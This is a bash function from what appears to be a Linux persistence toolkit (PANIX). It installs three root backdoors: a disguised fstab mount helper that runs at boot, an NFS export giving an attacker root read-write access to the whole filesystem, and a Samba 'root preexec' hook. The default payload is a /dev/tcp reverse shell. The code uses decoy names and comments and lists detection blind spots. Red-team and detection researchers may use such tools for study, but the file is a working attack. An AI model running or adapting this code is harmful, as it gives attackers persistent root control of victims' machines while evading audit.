setup_share() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local technique=""
	local attacker_ip=""
	local share_name=""

	# Share / mount persistence module.
	#
	# Provides three sub-techniques:
	#   --fstab   /etc/fstab mount helper persistence (root, any distro)
	#   --nfs     /etc/exports NFS backdoor ΓÇö exposes / to attacker (root, needs nfs-kernel-server)
	#   --samba   Samba root preexec ΓÇö runs command on SMB connection (root, needs samba)
	#
	# MITRE: T1037 (Boot or Logon Initialization Scripts) / T1021.002 (SMB)

	usage_share() {
		echo "Usage: ./panix.sh --share [SUB-TECHNIQUE] [OPTIONS]"
		echo ""
		echo "Sub-techniques (exactly one required):"
		echo "  --fstab              /etc/fstab mount helper (fires at boot)"
		echo "  --nfs                /etc/exports ΓÇö expose / to attacker (remote filesystem)"
		echo "  --samba              Samba root preexec ΓÇö run command on SMB connection"
		echo ""
		echo "Options for --fstab:"
		echo "  --default                Use default reverse shell payload"
		echo "    --ip <ip>                Callback IP"
		echo "    --port <port>            Callback port"
		echo "  --custom                 Use custom payload"
		echo "    --payload <script>       Path to payload script"
		echo ""
		echo "Options for --nfs:"
		echo "  --attacker-ip <ip>       Attacker IP allowed to mount / (REQUIRED)"
		echo ""
		echo "Options for --samba:"
		echo "  --default                Use default reverse shell payload"
		echo "    --ip <ip>                Callback IP"
		echo "    --port <port>            Callback port"
		echo "  --custom                 Use custom payload"
		echo "    --payload <script>       Path to payload script"
		echo "  --share-name <name>      Samba share name (default: print$)"
		echo ""
		echo "--examples                 Display command examples"
		echo "--help|-h                  Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--fstab )
				technique="fstab"
				;;
			--nfs )
				technique="nfs"
				;;
			--samba )
				technique="samba"
				;;
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--attacker-ip )
				shift
				attacker_ip="$1"
				;;
			--share-name )
				shift
				share_name="$1"
				;;
			--examples )
				echo "Examples:"
				echo ""
				echo "--fstab (mount helper at boot):"
				echo "sudo ./panix.sh --share --fstab --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--nfs (expose / to attacker):"
				echo "sudo ./panix.sh --share --nfs --attacker-ip 10.10.10.10"
				echo ""
				echo "--samba (root preexec on SMB connection):"
				echo "sudo ./panix.sh --share --samba --default --ip 10.10.10.10 --port 1337"
				echo "sudo ./panix.sh --share --samba --default --ip 10.10.10.10 --port 1337 --share-name data"
				exit 0
				;;
			--help|-h )
				usage_share
				exit 0
				;;
			* )
				echo "Invalid option for --share: $1"
				echo "Try './panix.sh --share --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate
	# ================================================================

	if [[ -z "$technique" ]]; then
		echo "[-] Error: Must specify a sub-technique: --fstab, --nfs, or --samba"
		echo "Try './panix.sh --share --help' for more information."
		exit 1
	fi

	if ! check_root; then
		echo "[-] Error: --share requires root privileges."
		exit 1
	fi

	# ================================================================
	# FSTAB SUB-TECHNIQUE (original setup_fstab logic)
	# ================================================================

	if [[ "$technique" == "fstab" ]]; then

		if [[ $default -eq 1 && $custom -eq 1 ]]; then
			echo "[-] Error: --default and --custom cannot be specified together."
			exit 1
		fi
		if [[ $default -eq 0 && $custom -eq 0 ]]; then
			echo "[-] Error: Either --default or --custom must be specified for --fstab."
			exit 1
		fi
		if [[ $default -eq 1 ]]; then
			if [[ -z "$ip" || -z "$port" ]]; then
				echo "[-] Error: --ip and --port must be specified when using --default."
				exit 1
			fi
			payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
		fi
		if [[ $custom -eq 1 && -z "$payload" ]]; then
			echo "[-] Error: --payload must be specified when using --custom."
			exit 1
		fi

		# ---- Verify fstab ----
		if [[ ! -f /etc/fstab ]]; then
			echo "[-] Error: /etc/fstab does not exist."
			exit 1
		fi

		# ---- Choose filesystem type ----
		local fs_type=""
		local fs_candidates=("lowmem" "cachefs" "sysstat" "overlayfs2" "quota_v2")
		for candidate in "${fs_candidates[@]}"; do
			if [[ -f "/sbin/mount.${candidate}" ]] || [[ -f "/usr/sbin/mount.${candidate}" ]]; then
				continue
			fi
			if grep -q "\\b${candidate}\\b" /etc/fstab 2>/dev/null; then
				continue
			fi
			fs_type="$candidate"
			break
		done
		if [[ -z "$fs_type" ]]; then
			echo "[-] Error: Could not find a suitable filesystem type name."
			exit 1
		fi
		echo "[*] Selected filesystem type: $fs_type"

		# ---- Determine sbin dir ----
		local sbin_dir="/sbin"
		if [[ -L /sbin ]] && [[ "$(readlink -f /sbin)" == "/usr/sbin" ]]; then
			sbin_dir="/usr/sbin"
		fi
		local helper_path="${sbin_dir}/mount.${fs_type}"
		local mountpoint="/var/cache/.mount-${fs_type}"
		echo "[*] Mount helper path: $helper_path"
		echo "[*] Mountpoint: $mountpoint"

		# ---- Create mount helper ----
		cat > "$helper_path" << 'HELPER_HEADER'
#!/bin/sh
# mount helper for system cache filesystem
MOUNTPOINT="${2:-/var/cache}"
mkdir -p "$MOUNTPOINT" 2>/dev/null
/bin/mount -t tmpfs -o size=1k,mode=0755,nosuid,nodev tmpfs "$MOUNTPOINT" 2>/dev/null
HELPER_HEADER
		cat >> "$helper_path" << HELPER_PAYLOAD
# Initialize cache subsystem
${payload} # PANIX
HELPER_PAYLOAD
		cat >> "$helper_path" << 'HELPER_FOOTER'
exit 0
HELPER_FOOTER
		chmod 0755 "$helper_path"
		echo "[+] Created mount helper: $helper_path"

		# ---- Create mountpoint ----
		mkdir -p "$mountpoint" 2>/dev/null
		echo "[+] Created mountpoint: $mountpoint"

		# ---- Add fstab entry ----
		if ! grep -q "# PANIX" /etc/fstab 2>/dev/null; then
			cp /etc/fstab /etc/fstab.panix.bak
			echo "[*] Backed up /etc/fstab to /etc/fstab.panix.bak"
		fi
		if grep -q "mount.${fs_type}.*# PANIX" /etc/fstab 2>/dev/null; then
			echo "[*] fstab entry already exists ΓÇö skipping."
		else
			echo "" >> /etc/fstab
			echo "# System cache filesystem # PANIX" >> /etc/fstab
			echo "none    ${mountpoint}    ${fs_type}    defaults,nofail,_netdev    0    0 # PANIX" >> /etc/fstab
			echo "[+] Added fstab entry for type '${fs_type}'"
		fi

		# ---- Reload and validate ----
		if command -v systemctl &>/dev/null; then
			systemctl daemon-reload 2>/dev/null
			echo "[+] Ran systemctl daemon-reload."
		fi
		echo "[*] Validating mount helper..."
		if mount -t "$fs_type" none "$mountpoint" 2>/dev/null; then
			echo "[+] Mount succeeded ΓÇö helper executed."
		elif "$helper_path" none "$mountpoint" 2>/dev/null; then
			echo "[+] Mount helper executed successfully."
		else
			echo "[!] Warning: Mount helper returned non-zero."
		fi

		# ---- Summary ----
		echo ""
		echo "[+] fstab mount helper persistence established!"
		echo "[*] Filesystem type: $fs_type"
		echo "[*] Mount helper:    $helper_path"
		echo "[*] Mountpoint:      $mountpoint"
		echo ""
		echo "[*] Triggers:"
		echo "    - Every system boot (systemd-fstab-generator ΓåÆ mount ΓåÆ helper)"
		echo "    - sudo mount -a"
		echo "    - sudo mount -t ${fs_type} none ${mountpoint}"
		return 0
	fi

	# ================================================================
	# NFS SUB-TECHNIQUE
	# ================================================================

	if [[ "$technique" == "nfs" ]]; then

		if [[ -z "$attacker_ip" ]]; then
			echo "[-] Error: --attacker-ip is required for --nfs."
			echo "    Example: sudo ./panix.sh --share --nfs --attacker-ip 10.10.10.10"
			exit 1
		fi

		# ---- Check NFS server ----
		local nfs_ok=0
		if command -v exportfs &>/dev/null; then
			nfs_ok=1
		elif [[ -f /etc/exports ]]; then
			nfs_ok=1
		fi

		if [[ $nfs_ok -eq 0 ]]; then
			echo "[-] Error: NFS kernel server does not appear to be installed."
			echo ""
			echo "[*] Install:"
			echo "    Debian/Ubuntu: sudo apt install nfs-kernel-server"
			echo "    RHEL/CentOS:   sudo yum install nfs-utils"
			echo "    Fedora:        sudo dnf install nfs-utils"
			exit 1
		fi

		local exports_file="/etc/exports"

		# ---- Backup ----
		if [[ -f "$exports_file" ]]; then
			if ! grep -q "PANIX_NFS" "$exports_file" 2>/dev/null; then
				cp -p "$exports_file" "${exports_file}.panix.bak"
				echo "[*] Backed up $exports_file ΓåÆ ${exports_file}.panix.bak"
			fi
		fi

		# ---- Inject export ----
		if grep -q "PANIX_NFS" "$exports_file" 2>/dev/null; then
			echo "[!] NFS export already exists ΓÇö skipping."
		else
			cat >> "$exports_file" << EXPORTS_EOF

# PANIX_NFS_START
# System recovery share
/ ${attacker_ip}(rw,sync,no_subtree_check,no_root_squash)
# PANIX_NFS_END
EXPORTS_EOF
			echo "[+] Added NFS export to $exports_file"
		fi

		# ---- Apply exports ----
		if command -v exportfs &>/dev/null; then
			exportfs -ra 2>/dev/null
			echo "[+] Applied NFS exports (exportfs -ra)."
		fi

		# ---- Ensure NFS server is running ----
		local nfs_svc=""
		for svc in nfs-kernel-server nfs-server nfs; do
			if systemctl list-unit-files "${svc}.service" &>/dev/null 2>&1; then
				nfs_svc="$svc"
				break
			fi
		done

		if [[ -n "$nfs_svc" ]]; then
			if ! systemctl is-active "$nfs_svc" &>/dev/null; then
				systemctl start "$nfs_svc" 2>/dev/null
				echo "[+] Started $nfs_svc service."
			else
				echo "[*] $nfs_svc is already running."
			fi
			if ! systemctl is-enabled "$nfs_svc" &>/dev/null; then
				systemctl enable "$nfs_svc" 2>/dev/null
				echo "[+] Enabled $nfs_svc on boot."
			fi
		else
			echo "[!] Warning: Could not find NFS server systemd service."
			echo "    Ensure NFS daemon is running."
		fi

		# ---- Summary ----
		echo ""
		echo "[+] NFS backdoor persistence established!"
		echo "[*] Export: / ΓåÆ ${attacker_ip} (rw, no_root_squash)"
		echo "[*] Config: $exports_file"
		echo ""
		echo "[!] IMPORTANT: This exposes the ENTIRE root filesystem to ${attacker_ip}."
		echo "    - The attacker can read/write ANY file as root (no_root_squash)."
		echo "    - This enables planting further persistence, reading secrets, etc."
		echo ""
		echo "[*] From attacker machine (${attacker_ip}):"
		echo "    mkdir /tmp/target_root"
		echo "    sudo mount -t nfs <target-ip>:/ /tmp/target_root"
		echo "    # Now browse the entire target filesystem as root"
		echo ""
		echo "[*] Survives reboots: yes (/etc/exports persists, NFS auto-starts)."
		echo ""
		echo "[*] Detection blind spot:"
		echo "    - /etc/exports is rarely audited for rogue entries"
		echo "    - NFS is a standard service on file servers"
		echo "    - no_root_squash looks like a misconfiguration, not an attack"
		return 0
	fi

	# ================================================================
	# SAMBA SUB-TECHNIQUE
	# ================================================================

	if [[ "$technique" == "samba" ]]; then

		if [[ $default -eq 1 && $custom -eq 1 ]]; then
			echo "[-] Error: --default and --custom cannot be specified together."
			exit 1
		fi
		if [[ $default -eq 0 && $custom -eq 0 ]]; then
			echo "[-] Error: Either --default or --custom must be specified for --samba."
			exit 1
		fi
		if [[ $default -eq 1 ]]; then
			if [[ -z "$ip" || -z "$port" ]]; then
				echo "[-] Error: --ip and --port must be specified when using --default."
				exit 1
			fi
		fi
		if [[ $custom -eq 1 && -z "$payload" ]]; then
			echo "[-] Error: --payload must be specified when using --custom."
			exit 1
		fi

		# ---- Check Samba ----
		local smb_conf=""
		for cf in /etc/samba/smb.conf /etc/smb.conf; do
			if [[ -f "$cf" ]]; then
				smb_conf="$cf"
				break
			fi
		done

		if [[ -z "$smb_conf" ]] && ! command -v smbd &>/dev/null; then
			echo "[-] Error: Samba does not appear to be installed."
			echo ""
			echo "[*] Install:"
			echo "    Debian/Ubuntu: sudo apt install samba"
			echo "    RHEL/CentOS:   sudo yum install samba"
			echo "    Fedora:        sudo dnf install samba"
			exit 1
		fi

		if [[ -z "$smb_conf" ]]; then
			smb_conf="/etc/samba/smb.conf"
		fi

		echo "[*] Using Samba config: $smb_conf"

		# ---- Create payload script ----
		local panix_dir="/usr/local/lib/.panix"
		local payload_script="${panix_dir}/.samba-payload"
		mkdir -p "$panix_dir"

		if [[ $default -eq 1 ]]; then
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
_smb_lf="/tmp/.samba-preexec.lock"
_smb_cd=30
if [ -f "\$_smb_lf" ]; then
    _smb_lt=\$(stat -c %Y "\$_smb_lf" 2>/dev/null || echo 0)
    _smb_now=\$(date +%s)
    if [ \$((_smb_now - _smb_lt)) -lt \$_smb_cd ]; then
        exit 0
    fi
fi
touch "\$_smb_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		else
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
_smb_lf="/tmp/.samba-preexec.lock"
_smb_cd=30
if [ -f "\$_smb_lf" ]; then
    _smb_lt=\$(stat -c %Y "\$_smb_lf" 2>/dev/null || echo 0)
    _smb_now=\$(date +%s)
    if [ \$((_smb_now - _smb_lt)) -lt \$_smb_cd ]; then
        exit 0
    fi
fi
touch "\$_smb_lf" 2>/dev/null
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		fi

		chmod 0755 "$payload_script"
		echo "[+] Created payload script: $payload_script"

		# ---- Backup smb.conf ----
		if ! grep -q "PANIX_SAMBA" "$smb_conf" 2>/dev/null; then
			cp -p "$smb_conf" "${smb_conf}.panix.bak"
			echo "[*] Backed up $smb_conf ΓåÆ ${smb_conf}.panix.bak"
		fi

		# ---- Find or create target share ----
		if [[ -z "$share_name" ]]; then
			# Default: try to inject into an existing share section
			# Look for commonly used shares
			local found_share=""
			for s in "homes" "printers" "public" "shared" "data"; do
				if grep -qiE "^\s*\[${s}\]" "$smb_conf" 2>/dev/null; then
					found_share="$s"
					break
				fi
			done

			if [[ -n "$found_share" ]]; then
				share_name="$found_share"
				echo "[*] Found existing share: [${share_name}]"
			else
				# No existing share ΓÇö inject into [global] or create a hidden share
				share_name="panix-ipc"
				echo "[*] No suitable share found ΓÇö will create [${share_name}]"
			fi
		fi

		# ---- Inject root preexec ----
		if grep -q "PANIX_SAMBA" "$smb_conf" 2>/dev/null; then
			echo "[!] Samba persistence already injected ΓÇö skipping."
		else
			if grep -qiE "^\s*\[${share_name}\]" "$smb_conf" 2>/dev/null; then
				# Inject root preexec into existing share section
				# Find the line number of the share header, then inject after it
				local share_line
				share_line=$(grep -niE "^\s*\[${share_name}\]" "$smb_conf" | head -1 | cut -d: -f1)

				if [[ -n "$share_line" ]]; then
					sed -i "${share_line}a\\
   # PANIX_SAMBA_START\\
   root preexec = ${payload_script}\\
   # PANIX_SAMBA_END" "$smb_conf"
					echo "[+] Injected root preexec into [${share_name}] section."
				fi
			else
				# Create a new hidden share
				cat >> "$smb_conf" << SMB_EOF

# PANIX_SAMBA_START
[${share_name}]
   comment = IPC Service
   path = /tmp
   browseable = no
   guest ok = yes
   root preexec = ${payload_script}
# PANIX_SAMBA_END
SMB_EOF
				echo "[+] Created hidden share [${share_name}] with root preexec."
			fi
		fi

		# ---- Reload Samba ----
		local smb_svc=""
		for svc in smbd smb samba; do
			if systemctl list-unit-files "${svc}.service" &>/dev/null 2>&1; then
				smb_svc="$svc"
				break
			fi
		done

		if [[ -n "$smb_svc" ]]; then
			if systemctl is-active "$smb_svc" &>/dev/null; then
				systemctl reload "$smb_svc" 2>/dev/null || systemctl restart "$smb_svc" 2>/dev/null
				echo "[+] Reloaded Samba service ($smb_svc)."
			else
				echo "[!] Samba is not running. Start: sudo systemctl start $smb_svc"
			fi
		else
			echo "[!] Could not find Samba systemd service."
		fi

		# ---- Summary ----
		echo ""
		echo "[+] Samba root preexec persistence established!"
		echo "[*] Config: $smb_conf"
		echo "[*] Share: [${share_name}]"
		echo "[*] Payload: $payload_script"

		if [[ $default -eq 1 ]]; then
			echo ""
			echo "[*] Mode: REVERSE SHELL"
			echo "[*] Callback: ${ip}:${port}"
			echo "[*] Attacker: nc -nvlp ${port}"
		fi

		echo ""
		echo "[!] IMPORTANT: root preexec runs AS ROOT on every SMB connection"
		echo "    to the [${share_name}] share."
		echo ""
		echo "[*] From attacker machine:"
		echo "    smbclient //\$(hostname -I | awk '{print \$1}')/${share_name} -N"
		echo "    or: smbclient //target-ip/${share_name} -N"
		echo ""
		echo "[*] Rate-limited to once per 30 seconds."
		echo "[*] Survives reboots: yes (smb.conf persists, Samba auto-starts)."
		echo ""
		echo "[*] Detection blind spot:"
		echo "    - smb.conf is rarely audited by security tools"
		echo "    - root preexec is a legitimate Samba feature"
		echo "    - SMB connections are normal traffic on file servers"
		return 0
	fi
}
